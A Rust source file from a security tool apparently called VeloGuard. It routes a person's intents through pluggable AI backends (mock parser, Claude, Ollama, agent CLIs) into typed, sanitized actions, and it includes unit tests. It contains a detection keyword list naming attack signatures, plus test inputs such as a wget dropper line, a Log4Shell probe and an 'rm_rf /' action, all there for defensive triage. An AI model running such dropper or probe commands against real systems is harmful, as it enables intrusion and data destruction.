//! The AI plane — pluggable, exactly as the architecture demands.
//!
//! Every brain turns a human *intent* into a structured action. The rest of
//! VeloGuard neither knows nor cares where that came from — and no matter the
//! brain, the action is still typed, IP-sanitized, policy-gated, consent-gated
//! and audited before it can reach the kernel. That structural guard is why a
//! weak (or remote) brain can be *wrong* but never *dangerous*.
//!
//!   mock     deterministic keyword parser; the offline fallback that always works
//!   snn      VeloGuard's in-process spiking neural net (its slot: `Snn` below)
//!   claude   Anthropic's Messages API (needs a key; only the intent leaves)
//!   ollama   a LOCAL model served by Ollama (private, free; no key, no cloud)
//!   <agent>  a coding agent from an agent plugin (claude-code, codex, kimi,
//!            hermes, openclaw — agent_plugins.rs): its CLI answers one-shot,
//!            tools off where possible, always in a throwaway sandbox
//!
//! claude/ollama/agents are OPT-IN: only what the person selects (`veloguard
//! use …`, or the setup wizard) is ever asked.

use crate::actions::{Action, ActionType};
use crate::pyjson::repr;
use crate::state::Cfg;
use crate::{agent_plugins, http, sys};
use regex::Regex;
use serde_json::{Map, Value, json};
use std::sync::OnceLock;

pub trait Brain {
    /// One intent → one typed action (not validated, not judged yet).
    fn parse(&self, intent: &str) -> Result<Action, String>;
    /// Free text in → text out (attack analysis, voice, the agent's turns).
    fn complete(&self, system: &str, user: &str, max_tokens: u32) -> Result<String, String>;
}

pub fn ip_re() -> &'static Regex {
    static R: OnceLock<Regex> = OnceLock::new();
    R.get_or_init(|| Regex::new(r"\b(\d{1,3}(?:\.\d{1,3}){3})\b").expect("a fixed pattern"))
}

/// Anti-hallucination: the only valid IP is one the person actually typed.
/// Applies to *every* brain — the guard never acts on an invented host.
fn resolve_ip(model_ip: Option<&str>, intent: &str) -> Option<String> {
    let typed = ip_re().find(intent).map(|m| m.as_str().to_string());
    // (a model's own address counts only when it's that one)
    model_ip.filter(|m| Some(*m) == typed.as_deref()).map(String::from).or(typed)
}

/// Untrusted text (SSIDs, file names, log lines, a brain's reasons): capped,
/// control characters out (terminal-escape tricks), tab and newline kept. The
/// real defence is structural — a brain can only propose a typed action — but
/// untrusted bytes shouldn't ride into the audit log or the model unfiltered.
pub fn sanitize(text: &str, limit: usize) -> String {
    text.chars().take(limit).filter(|c| matches!(c, '\t' | '\n') || !c.is_control()).collect()
}

fn build_action(data: &Value, intent: &str) -> Action {
    let intent = sanitize(intent, 4000);
    let kind = data.get("type").and_then(Value::as_str).and_then(ActionType::from_name).unwrap_or(ActionType::Noop);
    let mut params = Map::new();
    if matches!(kind, ActionType::BlockIp | ActionType::UnblockIp) {
        if let Some(ip) = resolve_ip(data.get("ip").and_then(Value::as_str), &intent) {
            params.insert("ip".into(), ip.into());
        }
    } else if let Some(t) = data.get("target").filter(|t| !t.is_null() && t.as_str() != Some("")) {
        params.insert("target".into(), t.clone());
    }
    let why = match data.get("rationale") { Some(Value::String(s)) => s.clone(), None | Some(Value::Null) => String::new(), Some(v) => v.to_string() };
    Action { kind, params, rationale: sanitize(&why, 4000) }
}

/// The first {...} in a model's reply (code fences and prose around it are fine).
pub fn json_object(text: &str) -> Option<Value> {
    let (s, e) = (text.find('{')?, text.rfind('}')?);
    serde_json::from_str::<Value>(text.get(s..=e)?).ok().filter(Value::is_object)
}

/// A chatty model is never fatal: no JSON, no action.
fn extract(text: &str) -> Value {
    json_object(text).unwrap_or_else(|| json!({"type": "noop", "rationale": "model did not return valid JSON"}))
}

const PARSE_SYSTEM: &str = "You map ONE security intent to ONE VeloGuard action. Reply with ONLY a JSON object and no prose: \
{\"type\": <one of block_ip, unblock_ip, list_blocked, vpn_up, vpn_down, quarantine, release_quarantine, kill_quarantine, \
sandbox_run, noop>, \"ip\": <IPv4 string or null>, \"target\": <string or null>, \"rationale\": <short reason>}. Only ever use an \
IP that appears verbatim in the intent; never invent one.";

// --- mock: keywords -----------------------------------------------------------------

/// Offline attack triage by common signatures — the 'basic' tier. Real
/// diagnosis needs a model.
pub fn heuristic_report(text: &str) -> String {
    let t = text.to_lowercase();
    let any = |v: &[&str]| v.iter().any(|s| t.contains(s));
    let mut sigs = Vec::new();
    if any(&["union select", "' or '1'='1", "sqlmap", " or 1=1"]) { sigs.push("SQL injection"); }
    if any(&["../", "%2e%2e"]) { sigs.push("path traversal"); }
    if any(&["/bin/sh", "wget ", "curl ", "chmod +x", "busybox"]) { sigs.push("remote code execution / dropper"); }
    if any(&["${jndi:"]) { sigs.push("Log4Shell (CVE-2021-44228) probe"); }
    if any(&["nmap", "masscan", "zgrab", "nikto"]) { sigs.push("automated scanner"); }
    if any(&["authorization: basic", "admin:", "root:", "password="]) { sigs.push("credential brute-force"); }
    if sigs.is_empty() { sigs.push("unclassified probe"); }
    let high = sigs.iter().any(|s| ["SQL injection", "remote code execution / dropper", "Log4Shell (CVE-2021-44228) probe"].contains(s));
    format!("[heuristic triage] Likely: {}. Severity: {}.\nThe SNN brain will produce a full diagnosis once integrated.",
            sigs.join(", "), if high { "HIGH" } else { "MEDIUM" })
}

pub struct Mock;

impl Brain for Mock {
    fn parse(&self, intent: &str) -> Result<Action, String> {
        static PID: OnceLock<Regex> = OnceLock::new();
        static NUM: OnceLock<Regex> = OnceLock::new();
        static RUN: OnceLock<Regex> = OnceLock::new();
        static BOX: OnceLock<Regex> = OnceLock::new();
        let first = |cell: &'static OnceLock<Regex>, pat: &str, s: &str| cell.get_or_init(|| Regex::new(pat).expect("a fixed pattern"))
            .captures(s).map(|c| c[1].to_string());
        let text = sanitize(intent, 4000).to_lowercase().trim().to_string();
        let any = |v: &[&str]| v.iter().any(|w| text.contains(w));
        let ip = resolve_ip(None, intent);
        let target = first(&PID, r"\bpid\s*(\d+)", &text).or_else(|| first(&NUM, r"\b(\d{2,})\b", &text));
        let act = |kind, key: &str, v: Option<String>, why: &str| {
            let mut a = Action::new(kind, json!({}));
            if let Some(v) = v { a.params.insert(key.into(), v.into()); }
            a.rationale = why.into();
            Ok(a)
        };
        use ActionType::*;
        // VPN first — "vpn off" must not be read as a block
        if any(&["vpn", "tunnel"]) {
            let t = any(&["tor"]).then(|| "tor".to_string());
            return if any(&["off", "down", "disconnect", "stop", "disable"]) { act(VpnDown, "target", t, "user asked to turn the VPN off") }
                   else { act(VpnUp, "target", t, "user asked to turn the VPN on") };
        }
        // kill/release before the bare verb: "kill quarantined 4321" isn't a new quarantine
        if any(&["kill", "wipe", "reject"]) && (any(&["process", "quarantine"]) || target.is_some()) {
            return act(KillQuarantine, "target", target, "kill and wipe quarantined process");
        }
        if any(&["release"]) || (any(&["trust"]) && any(&["process"])) {
            return act(ReleaseQuarantine, "target", target, "release process from quarantine");
        }
        if any(&["quarantine", "isolate", "suspicious"]) {
            return act(Quarantine, "target", target, "isolate an unknown process in RAM");
        }
        if any(&["sandbox", "virtual layer", "digital layer"]) || (any(&["run"]) && any(&["safely", "uncertain", "not sure", "unsure", "risky"])) {
            // (file names are case-sensitive: from what was typed, not the lower-cased copy)
            let raw = sanitize(intent, 4000);
            let t = first(&RUN, r"(?i)run\s+(\S+)", &raw).or_else(|| first(&BOX, r"(?i)sandbox\s+(\S+)", &raw));
            return act(SandboxRun, "target", t, "run in an isolated layer");
        }
        if any(&["unblock", "allow", "whitelist", "permit"]) { return act(UnblockIp, "ip", ip, "user asked to unblock an address"); }
        if any(&["block", "ban", "drop", "deny", "kill"]) && !(any(&["blocked"]) && ip.is_none() && any(&["list", "show", "what"])) {
            return act(BlockIp, "ip", ip, "user asked to block an address");
        }
        if any(&["list", "show", "what", "blocked"]) { return act(ListBlocked, "", None, "user asked to see the blocklist"); }
        act(Noop, "", None, "could not map intent to a known action")
    }

    fn complete(&self, _system: &str, user: &str, _max_tokens: u32) -> Result<String, String> {
        Ok(heuristic_report(user))
    }
}

// --- snn: the slot for the local spiking neural network ------------------------------
//
// The product thesis: an AI may run the machine, but ONLY through the guard —
// and this one runs in-process, with nothing leaving the box. The model's code
// goes here: load the weights from `path` (`veloguard model snn <path>`,
// default ~/.config/veloguard/snn/) on first use, then
//
//   parse     natural language in, ONE action out — {"type", "ip" (copied from
//             the intent), "target", "rationale"} through build_action, which
//             discards any address the person didn't type; policy still judges it
//   complete  free text in, text out — attack diagnosis, spoken replies
//
// Everything else (intents, voice, the honeypot's analyst, status) already
// comes here through `get("snn")`.

pub struct Snn {
    pub path: Option<String>,
}

pub const SNN_PENDING: &str = "the SNN model isn't wired in yet — this is the drop-in slot (rust/src/ai.rs, Snn). Until the model \
                               code lands, switch back with: veloguard use mock";

impl Brain for Snn {
    fn parse(&self, _intent: &str) -> Result<Action, String> {
        Err(SNN_PENDING.into())
    }

    fn complete(&self, _system: &str, _user: &str, _max_tokens: u32) -> Result<String, String> {
        Err(SNN_PENDING.into())
    }
}

// --- claude: Anthropic's Messages API --------------------------------------------------

const CLAUDE_API: &str = "https://api.anthropic.com/v1";
const CLAUDE_VERSION: &str = "2023-06-01";

/// Only the prompt leaves the machine; the key is read from the guard's state
/// (0600) or the environment, never logged, never on a command line.
pub struct Claude {
    pub model: String,
    pub key: Option<String>,
    api: String,
}

impl Claude {
    pub fn new(model: Option<&str>, key: Option<String>) -> Self {
        Claude { model: model.filter(|m| !m.is_empty()).or(crate::state::default_model("claude")).unwrap_or_default().to_string(), key,
                 api: CLAUDE_API.into() }
    }

    fn headers<'a>(&self, key: &'a str) -> [(&'static str, &'a str); 3] {
        [("content-type", "application/json"), ("x-api-key", key), ("anthropic-version", CLAUDE_VERSION)]
    }

    fn post(&self, system: &str, user: &str, max_tokens: u32) -> Result<String, String> {
        let key = self.key.as_deref().ok_or("no Claude API key — run `veloguard setup` or set ANTHROPIC_API_KEY")?;
        // Current Claude models think adaptively by default and thinking tokens
        // count against max_tokens — callers asking for 8 (voice YES/NO) or 300
        // (intent JSON) could get an empty answer back. Floor the budget; the
        // model still stops as soon as it has answered.
        let mut body = json!({"model": self.model, "max_tokens": max_tokens.max(2048), "messages": [{"role": "user", "content": user}]});
        if !system.is_empty() { body["system"] = system.into(); }
        let r = http::request(&format!("{}/messages", self.api), &self.headers(key), Some(&body.to_string()), 60)
            .map_err(|e| format!("Claude API unreachable ({e})"))?;
        if r.status != 200 {
            return Err(self.error(&r));
        }
        let data: Value = serde_json::from_slice(&r.body).map_err(|e| format!("Claude API answered something else ({e})"))?;
        Ok(data["content"].as_array().map(|a| a.iter().filter(|b| b["type"] == "text").filter_map(|b| b["text"].as_str()).collect::<String>())
            .unwrap_or_default().trim().to_string())
    }

    /// Does the API have this model? Some(why not) only on a definite no (a 404
    /// for it); offline, no key, anything else: None — can't tell.
    pub fn check_model(&self) -> Option<String> {
        let r = http::request(&format!("{}/models/{}", self.api, http::quote(&self.model)), &self.headers(self.key.as_deref()?)[1..], None, 15).ok()?;
        (r.status == 404).then(|| self.error(&r))
    }

    /// What went wrong, in the API's own words (its error body: a type and a
    /// message, never the key) — and for a model it doesn't know, which one and
    /// where to change it. Model ids aren't checked against a list here: new
    /// ones come out, and the API is what knows them.
    fn error(&self, r: &http::Response) -> String {
        let e = serde_json::from_slice::<Value>(&r.body).unwrap_or(Value::Null);
        let part = |k: &str, n: usize| sys::head(e["error"][k].as_str().unwrap_or(""), n).to_string();
        let (kind, msg) = (part("type", 60), part("message", 300));
        let mut t = format!("Claude API error {}", r.status);
        if !kind.is_empty() || !msg.is_empty() {
            t += &format!(" ({kind}{}{msg})", if msg.is_empty() { "" } else { ": " });
        }
        if r.status == 404 || kind == "not_found_error" {
            t += &format!(" — the model {} isn't one the API has: set another with `veloguard model claude <model>` (models.claude in \
                           ~/.config/veloguard/state.json)", repr(&self.model));
        } else if matches!(r.status, 401 | 403) || ["authentication_error", "permission_error"].contains(&kind.as_str()) {
            t += " — check the key: `veloguard key claude <API_KEY>`";
        }
        t
    }
}

impl Brain for Claude {
    fn parse(&self, intent: &str) -> Result<Action, String> {
        Ok(build_action(&extract(&self.post(PARSE_SYSTEM, &sanitize(intent, 4000), 300)?), intent))
    }

    fn complete(&self, system: &str, user: &str, max_tokens: u32) -> Result<String, String> {
        self.post(system, &sanitize(user, 8000), max_tokens)
    }
}

// --- ollama: a local model ------------------------------------------------------------

/// Private, free, offline. No key, and nothing leaves the machine (it talks to
/// 127.0.0.1:11434 by default).
pub struct Ollama {
    pub model: String,
    pub host: String,
}

impl Ollama {
    fn post(&self, system: &str, user: &str, max_tokens: u32, as_json: bool) -> Result<String, String> {
        let mut body = json!({"model": self.model, "stream": false, "options": {"num_predict": max_tokens},
                              "messages": [{"role": "system", "content": system}, {"role": "user", "content": user}]});
        if as_json { body["format"] = "json".into(); }
        let host = self.host.trim_end_matches('/');
        let off = |e: String| format!("Ollama unreachable at {host} ({e}) — is `ollama serve` running and the model pulled?");
        let r = http::request(&format!("{host}/api/chat"), &[("content-type", "application/json")], Some(&body.to_string()), 120).map_err(off)?;
        let data: Value = serde_json::from_slice(&r.body).unwrap_or(Value::Null);
        if r.status != 200 {
            return Err(off(data["error"].as_str().map(|e| sys::head(e, 300).to_string()).unwrap_or_else(|| format!("HTTP {}", r.status))));
        }
        Ok(data["message"]["content"].as_str().unwrap_or("").trim().to_string())
    }
}

impl Brain for Ollama {
    fn parse(&self, intent: &str) -> Result<Action, String> {
        Ok(build_action(&extract(&self.post(PARSE_SYSTEM, &sanitize(intent, 4000), 300, true)?), intent))
    }

    fn complete(&self, system: &str, user: &str, max_tokens: u32) -> Result<String, String> {
        self.post(system, &sanitize(user, 8000), max_tokens, false)
    }
}

// --- a coding agent's CLI ---------------------------------------------------------------

/// It gets exactly what the API brains get — the fixed system prompt and the
/// sanitized intent — and its answer goes through the same extraction and
/// building, so policy, consent and audit apply unchanged.
pub struct Agent {
    pub name: String,
    pub model: Option<String>,
}

impl Agent {
    fn ask(&self, system: &str, user: &str) -> Result<String, String> {
        agent_plugins::run_brain(&self.name, system, user, self.model.as_deref(), agent_plugins::BRAIN_TIMEOUT)
    }
}

impl Brain for Agent {
    fn parse(&self, intent: &str) -> Result<Action, String> {
        Ok(build_action(&extract(&self.ask(PARSE_SYSTEM, &sanitize(intent, 4000))?), intent))
    }

    fn complete(&self, system: &str, user: &str, _max_tokens: u32) -> Result<String, String> {
        self.ask(system, &sanitize(user, 8000))
    }
}

pub fn get(name: &str, cfg: &Cfg) -> Result<Box<dyn Brain>, String> {
    Ok(match name {
        "mock" => Box::new(Mock),
        "snn" => Box::new(Snn { path: cfg.model.clone() }),
        "claude" => Box::new(Claude::new(cfg.model.as_deref(), cfg.key.clone())),
        "ollama" => Box::new(Ollama { model: cfg.model.clone().unwrap_or_else(|| "llama3.1".into()),
                                      host: cfg.host.clone().unwrap_or_else(|| crate::state::DEFAULT_OLLAMA_HOST.into()) }),
        _ if agent_plugins::get(name).is_some() => Box::new(Agent { name: name.into(), model: cfg.model.clone() }),
        _ => return Err(format!("unknown adapter: {} (choices: {})", repr(name), crate::state::providers().join(", "))),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::http::tests::serve;

    fn mock(s: &str) -> (String, Value) {
        let a = Mock.parse(s).unwrap();
        (a.kind.name().to_string(), Value::Object(a.params))
    }

    #[test]
    fn keywords_to_actions() {
        for (intent, kind, params) in [
            ("block 203.0.113.10", "block_ip", json!({"ip": "203.0.113.10"})),
            ("please unblock 203.0.113.10 now", "unblock_ip", json!({"ip": "203.0.113.10"})),
            ("block that bad guy", "block_ip", json!({})),
            ("show me what's blocked", "list_blocked", json!({})),
            ("turn the vpn off", "vpn_down", json!({})),
            ("VPN on through Tor", "vpn_up", json!({"target": "tor"})),
            ("quarantine pid 4321", "quarantine", json!({"target": "4321"})),
            ("kill quarantined 4321", "kill_quarantine", json!({"target": "4321"})),
            ("release process 4321", "release_quarantine", json!({"target": "4321"})),
            ("run ./Setup.AppImage safely", "sandbox_run", json!({"target": "./Setup.AppImage"})),
            ("hello there", "noop", json!({})),
        ] {
            assert_eq!(mock(intent), (kind.to_string(), params), "{intent}");
        }
    }

    #[test]
    fn a_brain_cant_invent_an_address_or_an_action() {
        let b = |d: Value, i: &str| build_action(&d, i);
        assert_eq!(b(json!({"type": "block_ip", "ip": "8.8.8.8"}), "block 203.0.113.9").params["ip"], "203.0.113.9");
        assert!(b(json!({"type": "block_ip", "ip": "8.8.8.8"}), "block the attacker").params.is_empty());
        assert_eq!(b(json!({"type": "rm_rf", "target": "/"}), "x").kind, ActionType::Noop);
        assert_eq!(b(json!({"type": "vpn_up", "rationale": "a\u{1b}[31mb\u{9b}c"}), "x").rationale, "a[31mbc");
        assert_eq!(extract("```json\n{\"type\": \"vpn_up\"}\n```")["type"], "vpn_up");
        assert_eq!(extract("Sure: {\"type\": \"block_ip\", \"ip\": \"203.0.113.10\"}")["ip"], "203.0.113.10");
        assert_eq!(extract("I'd rather not")["type"], "noop");
        assert_eq!(extract("[1, 2]")["type"], "noop");
    }

    #[test]
    fn offline_triage() {
        assert!(heuristic_report("GET /?q=${jndi:ldap://x}").contains("Log4Shell"));
        assert!(heuristic_report("cd /tmp; wget http://x/a.sh").contains("Severity: HIGH"));
        assert!(heuristic_report("hi").contains("unclassified probe. Severity: MEDIUM"));
    }

    fn claude(answers: Vec<(u16, &'static str)>) -> (Claude, std::sync::mpsc::Receiver<String>) {
        let (url, rx) = serve(answers);
        (Claude { model: "some-model".into(), key: Some("sk-test".into()), api: url }, rx)
    }

    #[test]
    fn claude_answers_and_parses() {
        let (c, rx) = claude(vec![
            (200, r#"{"content": [{"type": "thinking", "thinking": "…"}, {"type": "text", "text": " hello "}, {"type": "text", "text": "you "}]}"#),
            (200, r#"{"content": [{"type": "text", "text": "{\"type\": \"block_ip\", \"ip\": \"203.0.113.7\"}"}]}"#)]);
        assert_eq!(c.complete("sys", "hi\u{0}", 8).unwrap(), "hello you");
        let sent = rx.recv().unwrap();
        assert!(sent.contains("POST /messages") && sent.contains("x-api-key: sk-test") && sent.contains("anthropic-version: 2023-06-01"), "{sent}");
        let body: Value = serde_json::from_str(sent.split_once("\r\n\r\n").unwrap().1).unwrap();
        assert_eq!((body["max_tokens"].as_i64(), body["system"].as_str(), body["messages"][0]["content"].as_str()), (Some(2048), Some("sys"), Some("hi")));
        assert_eq!(c.parse("block 203.0.113.7").unwrap().params["ip"], "203.0.113.7");
        let no_key = Claude::new(None, None);
        assert!(no_key.complete("", "x", 5).unwrap_err().contains("no Claude API key") && no_key.check_model().is_none());
    }

    #[test]
    fn claude_errors_say_what_to_do() {
        let (c, _rx) = claude(vec![
            (404, r#"{"error": {"type": "not_found_error", "message": "model: some-model"}}"#),
            (401, r#"{"error": {"type": "authentication_error", "message": "invalid x-api-key"}}"#), (403, "<html>"), (529, "{}"),
            (404, r#"{"error": {"type": "not_found_error", "message": "model: some-model"}}"#), (200, "{}"), (500, "")]);
        let e = c.complete("", "x", 5).unwrap_err();
        assert!(e.contains("404 (not_found_error: model: some-model)") && e.contains("the model 'some-model' isn't one the API has"), "{e}");
        assert!(e.contains("veloguard model claude"), "{e}");
        let e = c.complete("", "x", 5).unwrap_err();
        assert!(e.contains("invalid x-api-key") && e.contains("check the key: `veloguard key claude") && !e.contains("sk-test"), "{e}");
        assert!(c.complete("", "x", 5).unwrap_err().contains("error 403 — check the key"));
        assert_eq!(c.complete("", "x", 5).unwrap_err(), "Claude API error 529");
        assert!(c.check_model().unwrap().contains("some-model"));
        assert!(c.check_model().is_none() && c.check_model().is_none()); // it has it; can't tell
        let off = Claude { api: "http://127.0.0.1:9".into(), ..c };
        assert!(off.check_model().is_none() && off.complete("", "x", 5).unwrap_err().starts_with("Claude API unreachable ("));
    }

    #[test]
    fn ollama_answers_or_says_why_not() {
        let (url, rx) = serve(vec![(200, r#"{"message": {"content": "{\"type\": \"vpn_up\"}"}}"#), (404, r#"{"error": "model 'x' not found"}"#)]);
        let o = Ollama { model: "x".into(), host: format!("{url}/") };
        assert_eq!(o.parse("vpn on").unwrap().kind, ActionType::VpnUp);
        assert!(rx.recv().unwrap().contains("\"format\":\"json\""));
        let e = o.complete("s", "u", 10).unwrap_err();
        assert!(e.contains("model 'x' not found") && e.contains("ollama serve"), "{e}");
    }
}
